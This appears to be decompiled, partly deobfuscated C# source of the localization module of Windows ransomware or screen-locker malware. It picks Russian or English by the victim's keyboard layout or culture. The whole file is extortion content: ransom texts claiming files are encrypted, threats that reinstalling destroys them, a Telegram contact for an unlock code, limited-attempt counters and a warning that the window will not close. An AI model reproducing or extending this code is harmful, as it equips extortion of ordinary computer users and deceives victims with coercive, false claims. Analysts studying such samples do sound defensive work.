using System;
using System.Globalization;

// Token: 0x0200000E RID: 14
internal static class Localization  // was 7C8FFE37
{
	// Token: 0x06000054 RID: 84 RVA: 0x0016EA68 File Offset: 0x0016CE68
	private static bool DetectRussian()  // was 46294D30
	{
		try
		{
			object inputLanguage = CallProxy.Targets[23 /*InputLanguage.Current*/]();
			CultureInfo cultureInfo = ((inputLanguage != null) ? InputLanguageShim.GetCulture(inputLanguage) : null);
			if (cultureInfo != null)
			{
				return CallProxy.Targets[150 /*String.Equals(cmp)*/](CallProxy.Targets[413 /*TwoLetterISOLanguageName*/](cultureInfo), "ru", StringComparison.OrdinalIgnoreCase);
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("layout detect failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
		bool isRussian;
		try
		{
			isRussian = CallProxy.Targets[56 /*String.Equals*/](CallProxy.Targets[413 /*TwoLetterISOLanguageName*/](CallProxy.Targets[67 /*CurrentCulture*/]()), "ru");
		}
		catch (Exception ex2)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("culture detect failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex2)));
			isRussian = false;
		}
		return isRussian;
	}

	// Token: 0x17000006 RID: 6
	// (get) Token: 0x06000055 RID: 85 RVA: 0x000021F2 File Offset: 0x000005F2
	internal static string Language  // was 41813A14
	{
		get
		{
			if (!Localization.isRussian)
			{
				return "en";
			}
			return "ru";
		}
	}

	// Token: 0x17000007 RID: 7
	// (get) Token: 0x06000056 RID: 86 RVA: 0x00002206 File Offset: 0x00000606
	internal static string RansomMessage  // was 208572BE
	{
		get
		{
			return Localization.Pick("Windows заблокирован. Все файлы зашифрованы.\r\nОбход невозможен: переустановка уничтожит файлы безвозвратно.\r\nНапишите в Telegram за кодом доступа.", "Windows is locked. All your files are encrypted.\r\nThere is no way around it: reinstalling destroys your files.\r\nContact us on Telegram to receive the access code.");
		}
	}

	// Token: 0x17000008 RID: 8
	// (get) Token: 0x06000057 RID: 87 RVA: 0x00002217 File Offset: 0x00000617
	internal static string CodePrompt  // was 38AE0DB4
	{
		get
		{
			return Localization.Pick("Введите код для разблокировки:", "Enter the unlock code:");
		}
	}

	// Token: 0x17000009 RID: 9
	// (get) Token: 0x06000058 RID: 88 RVA: 0x00002228 File Offset: 0x00000628
	internal static string Headline  // was B494571E
	{
		get
		{
			return Localization.Pick("Ваши файлы заблокированы!", "Your files are locked!");
		}
	}

	// Token: 0x1700000A RID: 10
	// (get) Token: 0x06000059 RID: 89 RVA: 0x00002239 File Offset: 0x00000639
	internal static string ContactPrompt  // was FA17A93B
	{
		get
		{
			return Localization.Pick("Чтобы получить код, напишите:", "To get the code, contact:");
		}
	}

	// Token: 0x1700000B RID: 11
	// (get) Token: 0x0600005A RID: 90 RVA: 0x0000224A File Offset: 0x0000064A
	internal static string SubmitButtonText  // was D0BB7609
	{
		get
		{
			return Localization.Pick("Ввод [ Enter ]", "Submit [ Enter ]");
		}
	}

	// Token: 0x1700000C RID: 12
	// (get) Token: 0x0600005B RID: 91 RVA: 0x0000225B File Offset: 0x0000065B
	internal static string DecryptingText  // was 52A20BB2
	{
		get
		{
			return Localization.Pick("Расшифровка...", "Decrypting...");
		}
	}

	// Token: 0x1700000D RID: 13
	// (get) Token: 0x0600005C RID: 92 RVA: 0x0000226C File Offset: 0x0000066C
	internal static string LastAttemptUsed  // was C02E0E2E
	{
		get
		{
			return Localization.Pick("Последняя попытка исчерпана.", "This was your last attempt.");
		}
	}

	// Token: 0x0600005D RID: 93 RVA: 0x0016EBA8 File Offset: 0x0016CFA8
	internal static string CloseWarning(int attemptsLeft)  // was 2B1AE1B1
	{
		string pattern = Localization.Pick("Закрыть не получится. Осталось попыток: {0}", "It will not close. Attempts left: {0}");
		string message;
		try
		{
			message = CallProxy.Targets[436 /*String.Format*/](pattern, attemptsLeft);
		}
		catch (FormatException ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("close-warning pattern invalid: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
			message = pattern;
		}
		return message;
	}

	// Token: 0x1700000E RID: 14
	// (get) Token: 0x0600005E RID: 94 RVA: 0x0000227D File Offset: 0x0000067D
	internal static string OneAttemptLeft  // was 80843703
	{
		get
		{
			return Localization.Pick("Осталась одна попытка.", "One attempt left.");
		}
	}

	// Token: 0x1700000F RID: 15
	// (get) Token: 0x0600005F RID: 95 RVA: 0x0000228E File Offset: 0x0000068E
	internal static string CodeAccepted  // was B7139032
	{
		get
		{
			return Localization.Pick("Код принят. Система разблокирована.", "Code accepted. The system is unlocked.");
		}
	}

	// Token: 0x06000060 RID: 96 RVA: 0x0016EC34 File Offset: 0x0016D034
	internal static string WrongCodeMessage(int attemptsLeft)  // was 8DB3DC84
	{
		string pattern = Localization.Pick("Неверный код. Осталось попыток: {0}", "Wrong code. Attempts left: {0}");
		string message;
		try
		{
			message = CallProxy.Targets[436 /*String.Format*/](pattern, attemptsLeft);
		}
		catch (FormatException ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("wrong-code pattern invalid: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
			message = pattern;
		}
		return message;
	}

	// Token: 0x17000010 RID: 16
	// (get) Token: 0x06000061 RID: 97 RVA: 0x0000229F File Offset: 0x0000069F
	internal static string TitleBlocked  // was E91BF88D
	{
		get
		{
			if (!Localization.isRussian)
			{
				return "Blocked";
			}
			return "Заблокировано";
		}
	}

	// Token: 0x17000011 RID: 17
	// (get) Token: 0x06000062 RID: 98 RVA: 0x000022B3 File Offset: 0x000006B3
	internal static string TitleWarning  // was 5C8972B3
	{
		get
		{
			if (!Localization.isRussian)
			{
				return "Warning";
			}
			return "Внимание";
		}
	}

	// Token: 0x17000012 RID: 18
	// (get) Token: 0x06000063 RID: 99 RVA: 0x000022C7 File Offset: 0x000006C7
	internal static string TitleError  // was F58E4388
	{
		get
		{
			if (!Localization.isRussian)
			{
				return "Error";
			}
			return "Ошибка";
		}
	}

	// Token: 0x17000013 RID: 19
	// (get) Token: 0x06000064 RID: 100 RVA: 0x000022DB File Offset: 0x000006DB
	internal static string TitleFinal  // was 7296A1B4
	{
		get
		{
			if (!Localization.isRussian)
			{
				return "Final";
			}
			return "Финал";
		}
	}

	// Token: 0x17000014 RID: 20
	// (get) Token: 0x06000065 RID: 101 RVA: 0x000022EF File Offset: 0x000006EF
	internal static string TitleAccessGranted  // was 0C263A30
	{
		get
		{
			if (!Localization.isRussian)
			{
				return "Access granted";
			}
			return "Доступ разрешён";
		}
	}

	// Token: 0x17000015 RID: 21
	// (get) Token: 0x06000066 RID: 102 RVA: 0x00002303 File Offset: 0x00000703
	internal static string TitleStartupError  // was A1929232
	{
		get
		{
			if (!Localization.isRussian)
			{
				return "Startup error";
			}
			return "Ошибка запуска";
		}
	}

	// Token: 0x06000067 RID: 103 RVA: 0x0016BDBC File Offset: 0x0016A1BC
	internal static string StartupFailedMessage(string errorText, string logPath)  // was 13044C10
	{
		if (!Localization.isRussian)
		{
			return CallProxy.Targets[7 /*Concat4*/]("Startup failed.\n\n", errorText, "\n\nLog: ", logPath);
		}
		return StringShim.Concat("Запуск прерван.\n\n", errorText, "\n\nЛог: ", logPath);
	}

	// Token: 0x06000068 RID: 104 RVA: 0x00002343 File Offset: 0x00000743
	private static string Pick(string russian, string english)  // was 47863415
	{
		if (!Localization.isRussian)
		{
			return english;
		}
		return russian;
	}

	// Token: 0x0400005D RID: 93
	private static readonly bool isRussian = Localization.DetectRussian();  // was B98F6515

	// Token: 0x0400005E RID: 94
	private const string RansomMessageRu = "Windows заблокирован. Все файлы зашифрованы.\r\nОбход невозможен: переустановка уничтожит файлы безвозвратно.\r\nНапишите в Telegram за кодом доступа.";  // was EB3C8FA7

	// Token: 0x0400005F RID: 95
	private const string RansomMessageEn = "Windows is locked. All your files are encrypted.\r\nThere is no way around it: reinstalling destroys your files.\r\nContact us on Telegram to receive the access code.";  // was 4EBE372A

	// Token: 0x04000060 RID: 96
	private const string HeadlineRu = "Ваши файлы заблокированы!";  // was C990D015

	// Token: 0x04000061 RID: 97
	private const string HeadlineEn = "Your files are locked!";  // was 5212D8B7

	// Token: 0x04000062 RID: 98
	private const string CodePromptRu = "Введите код для разблокировки:";  // was 32182907

	// Token: 0x04000063 RID: 99
	private const string CodePromptEn = "Enter the unlock code:";  // was FFB06430

	// Token: 0x04000064 RID: 100
	private const string ContactPromptRu = "Чтобы получить код, напишите:";  // was C5BD5205

	// Token: 0x04000065 RID: 101
	private const string ContactPromptEn = "To get the code, contact:";  // was 0B3C9FBE

	// Token: 0x04000066 RID: 102
	private const string SubmitButtonRu = "Ввод [ Enter ]";  // was 6FA4143E

	// Token: 0x04000067 RID: 103
	private const string SubmitButtonEn = "Submit [ Enter ]";  // was CE07F087

	// Token: 0x04000068 RID: 104
	private const string DecryptingRu = "Расшифровка...";  // was E0A0CD22

	// Token: 0x04000069 RID: 105
	private const string DecryptingEn = "Decrypting...";  // was 8F90EBB7

	// Token: 0x0400006A RID: 106
	private const string WrongCodeRu = "Неверный код. Осталось попыток: {0}";  // was 29288EA1

	// Token: 0x0400006B RID: 107
	private const string WrongCodeEn = "Wrong code. Attempts left: {0}";  // was EE858A3A

	// Token: 0x0400006C RID: 108
	private const string LastAttemptRu = "Последняя попытка исчерпана.";  // was 722BE39B

	// Token: 0x0400006D RID: 109
	private const string LastAttemptEn = "This was your last attempt.";  // was 6D03F809

	// Token: 0x0400006E RID: 110
	private const string CloseWarningRu = "Закрыть не получится. Осталось попыток: {0}";  // was D72E3029

	// Token: 0x0400006F RID: 111
	private const string CloseWarningEn = "It will not close. Attempts left: {0}";  // was 17BD0905

	// Token: 0x04000070 RID: 112
	private const string OneAttemptLeftRu = "Осталась одна попытка.";  // was 618BB390

	// Token: 0x04000071 RID: 113
	private const string OneAttemptLeftEn = "One attempt left.";  // was 52BA4A30

	// Token: 0x04000072 RID: 114
	private const string CodeAcceptedRu = "Код принят. Система разблокирована.";  // was 22802B33

	// Token: 0x04000073 RID: 115
	private const string CodeAcceptedEn = "Code accepted. The system is unlocked.";  // was C129B112
}
